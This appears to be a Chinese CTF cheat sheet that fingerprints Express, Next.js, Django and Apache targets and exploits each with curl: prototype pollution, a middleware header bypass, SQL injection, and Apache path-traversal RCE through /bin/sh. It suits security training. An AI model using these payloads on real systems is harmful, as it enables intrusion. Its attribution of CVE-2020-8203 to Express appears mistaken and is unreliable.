##  一、 MERN 堆栈 (Node.js / Express)

### 1. 指纹识别

- **HTTP 头**：`X-Powered-By: Express`
- **Cookie**：`connect.sid`
- **异常页面**：404 返回纯文本 `Cannot GET /xxx`

### 2. 漏洞原理

- **漏洞名称**：原型链污染 (Prototype Pollution) - CVE-2020-8203
- **成因**：Express 的 JSON 合并函数未过滤 `__proto__`。攻击者传参污染全局对象原型，导致普通用户凭空获得管理员权限。

### 3. 实战复现

> ⚠️ **前置条件**：必须带 `-c` 保存会话，且带 `-H "Content-Type: application/json"`。

```bash
# 第一步：保存 Cookie**  
curl -c cookies.txt http://10.48.168.35:3000/

# 第二步：发送污染包
curl -b cookies.txt -X POST http://10.48.168.35:3000/api/user/update -H "Content-Type: application/json" -d '{"__proto__": {"isAdmin": true}}'

# 第三步：访问管理员路由拿 Flag
curl -b cookies.txt http://10.48.168.35:3000/api/admin/flag

```

## ⚛️ 二、 Next.js (React 框架)

### 1. 指纹识别

- **HTTP 头**：`X-Powered-By: Next.js`、`x-nextjs-cache`
- **HTML 源码**：搜索 `window.__next_f`（App Router 生产模式标志）

### 2. 漏洞原理

- **漏洞名称**：中间件认证绕过 - CVE-2025-29927 (CVSS 9.1)
- **成因**：`x-middleware-subrequest` 用于内部子请求跳过中间件。框架未校验来源，外部伪造该头即可绕过认证。

### 3. 实战复现

> ⚠️ **注意**：头值重复 5 次触发最大递归。若源码在 `src` 目录，需写成 `src/middleware:src/middleware...`

```bash
curl -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware" http://10.48.168.35:3001/dashboard
```


## 🐍 三、 Django (Python 框架)

### 1. 指纹识别

- **HTTP 头**：`Server: WSGIServer/0.2 CPython`
- **Cookie**：`csrftoken`
- **HTML 源码**：表单中存在 `csrfmiddlewaretoken` 隐藏字段

### 2. 漏洞原理

- **漏洞名称**：ORDER BY SQL 注入 - CVE-2021-35042 (CVSS 9.8)
- **成因**：开发者绕过 ORM 拼接 `order` 参数。利用 MySQL `updatexml()` 的 XPath 报错机制，将查询结果塞入报错信息中回显。

### 3. 实战复现

> ⚠️ **注意**：该方法**仅在 `DEBUG = True` 时有效**。生产环境若关闭 Debug，需改用时间盲注（SLEEP()）。

**提取数据库名**：  
```bash
curl -s "http://10.48.168.35:8000/products/?order=updatexml(1,concat(0x7e,(select%20database())),1)" | grep -o '~[0-9a-zA-Z_][^&]*'
```


## 🐧 四、 LAMP (Linux + Apache + MySQL + PHP)

### 1. 指纹识别

- **HTTP 头**：`Server: Apache/2.4.49 (Unix)`
- **路径**：`/cgi-bin/` 存在且返回 403

### 2. 漏洞原理

- **漏洞名称**：目录穿越 + `mod_cgi` RCE - CVE-2021-41773 (CVSS 9.8)
- **成因**：Apache 2.4.49 路径解码顺序出错（先过滤 `../` 后解码），导致 `.%2e/` 绕过。结合 CGI 可穿越到 `/bin/sh` 执行系统命令。

### 3. 实战复现

> ⚠️ **注意**：必须加 `--path-as-is`！否则 curl 会自动清理 `.%2e/` 导致攻击失败。

**确认 RCE**：  
```bash
curl -s --path-as-is "http://10.48.168.35:8080/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh" --data 'echo Content-Type: text/plain; echo; id'
```

**读取 Flag**：  
```bash
curl -s --path-as-is "http://10.48.168.35:8080/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh" --data 'echo Content-Type: text/plain; echo; cat /flag.txt'
```

## 🤖 五、 自动化指纹 (Nikto)

- **命令**：`nikto -h http://target:PORT`
- **作用**：快速读取 HTTP 头，探测危险方法、缺失安全头及版本。
- **认知**：Nikto 只能做“初筛”，业务逻辑漏洞（如 Django SQLi）和复杂 Header 绕过还得靠手工 `curl` 测试。


## 📊 实战 CVE 速查表

|技术栈|指纹|CVE 编号|CVSS|攻击点|
|---|---|---|---|---|
|**Express**|`X-Powered-By: Express`|CVE-2020-8203|7.4|`__proto__` 原型链污染|
|**Next.js**|`window.__next_f`|CVE-2025-29927|9.1|`x-middleware-subrequest` 头绕过|
|**Django**|`csrfmiddlewaretoken`|CVE-2021-35042|9.8|`order` 参数 `updatexml()` 报错注入|
|**Apache**|`Apache/2.4.49`|CVE-2021-41773|9.8|`.%2e/` 编码穿越 + CGI RCE|